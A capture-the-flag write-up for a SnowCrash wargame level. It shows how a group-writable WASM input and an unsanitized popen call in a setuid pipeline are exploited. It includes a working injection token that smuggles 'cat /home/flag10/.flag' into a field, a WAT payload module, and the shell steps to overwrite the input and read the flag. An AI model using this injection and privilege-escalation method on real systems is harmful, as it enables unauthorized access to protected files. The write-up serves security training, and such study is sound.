# Level10 - enzo_runner :

## 🔍 1. Looking for clues

Following the same methodology as the previous levels, we check the setuid
binary and its directory:

    level10@snowcrash:~$ ls -la /opt/snowcrash/level10/
    -r-sr-x---  1 flag10 level10 16528 Jun  9 2026 enzo_runner
    -rw-rw----  1 flag10 level10   724 Jun  9 2026 enzo.wasm
    -rwxr-x---  1 flag10 level10    95 Jun  9 2026 pipeline.sh
    -rw-r-----  1 flag10 level10  3067 Jun  9 2026 validate.js

`pipeline.sh` is readable and shows the pipeline run by the setuid binary:

    #!/bin/bash
    wasmtime /opt/snowcrash/level10/enzo.wasm | qjs /opt/snowcrash/level10/validate.js

`enzo_runner` (setuid `flag10`) does `setresuid`/`setresgid` then `fork`s and
`execl`s `wasmtime` and `qjs` through a pipe — so whatever token `enzo.wasm`
prints on stdout is fed straight into `validate.js`, running fully as `flag10`.

## 🔬 2. Analysis

`validate.js` is obfuscated but readable. It expects a line on stdin of the
form `v1:<value>:<signature>` and goes through a validation chain:

- version must be `v1`
- `<value>` must not be a prototype-pollution-style reserved word
- `<signature>` must equal a **custom FNV-1a-style hash** of `<value>`,
  computed and checked entirely in JS — and fully reproducible by us
- on success, a dispatch key is derived from `hash('1' + signature.slice(0,2))`
  and looked up in a table of three hardcoded actions, each built as a raw
  shell string fed to `std.popen(cmd, 'r')`:

```text
logger -t appd <value>
systemctl reload <value>
ping -c1 <value>
```

`<value>` is concatenated directly into the command with **no sanitization or
escaping** — a textbook shell command injection, gated only by getting past
the hash-based signature and dispatch-key checks.

Two things make this exploitable:
- `enzo.wasm` is **group-writable** (group `level10`), and `level10` is a
  member of that group — we can replace the input entirely.
- The hash function and the three dispatch keys are fully visible in the
  script, so we can brute-force a `<value>` whose signature hash starts with
  one of the three required hex prefixes (`fc`, `d0`, `a4`), to land on a
  valid dispatch key without knowing any secret.

## 🛠️ 3. Resolution

We compute the FNV-1a hash of a candidate injection payload, then brute-force
a numeric suffix until the hash's first two hex characters match one of the
three valid prefixes:

    level10@snowcrash:~$ qjs /tmp/bruteforce.js
    ; cat /home/flag10/.flag > /tmp/pwn10 ; echo X53
    a492f646

(`a4` matches the `ping` dispatch key — any of the three would have worked.)

With a valid `token = v1:<payload>:a492f646` ready, we no longer need to call
`enzo.wasm` through `wasmtime` at all: we just need `validate.js` to receive
this exact line on stdin **while running as `flag10`**. The simplest way is
to make `enzo.wasm` itself print our token, since `enzo_runner` pipes its
stdout straight into `validate.js` for us, already privileged.

A minimal WASI module in WAT, writing our token to stdout via `fd_write`:

```wat
(module
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (memory (export "memory") 1)
  (data (i32.const 8) "v1:; cat /home/flag10/.flag > /tmp/pwn10 ; echo X53:a492f646\n")
  (func $main (export "_start")
    (i32.store (i32.const 0) (i32.const 8))
    (i32.store (i32.const 4) (i32.const 61))
    (call $fd_write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 100))
    drop)
)
```
    level10@snowcrash:~$ wat2wasm /tmp/enzo.wat -o /tmp/enzo.wasm
    level10@snowcrash:~$ cp /tmp/enzo.wasm /opt/snowcrash/level10/enzo.wasm
    level10@snowcrash:~$ rm -f /tmp/pwn10
    level10@snowcrash:~$ /opt/snowcrash/level10/enzo_runner
    ping: usage error: Destination address required

The `ping` error is expected and harmless — it's the dispatch action itself
failing on an empty/invalid destination, but by then the shell string has
already run in full, including our injected `cat` redirection before the `;`.

## 🔑 4. Validation

    level10@snowcrash:~$ cat /tmp/pwn10
    g457ws0du8osi4t4tlea00cxe

**Flag :** `g457ws0du8osi4t4tlea00cxe`

(`level10` is the last regular level of this build of SnowCrash — `/etc/passwd`
confirms there is no `level11` account, only `flag00`–`flag10` and the
`flagbonus01`–`flagbonus05` bonus levels.)

### 💡 Key Takeaway:

- A validation layer that looks cryptographically strict (custom hash,
  signature checking, prototype-pollution guard) can still hide a plain
  command injection a few lines later — the moment user-controlled data is
  concatenated into a shell string for `popen`/`system`, the earlier checks
  are decoration, not protection.
- When the exact hashing/signing algorithm is visible client-side (or in a
  readable script run by the privileged process itself), it's not a secret —
  it's a brute-forcing recipe, and group-writable "input" artifacts
  (`enzo.wasm` here) are as good as controlling the request directly.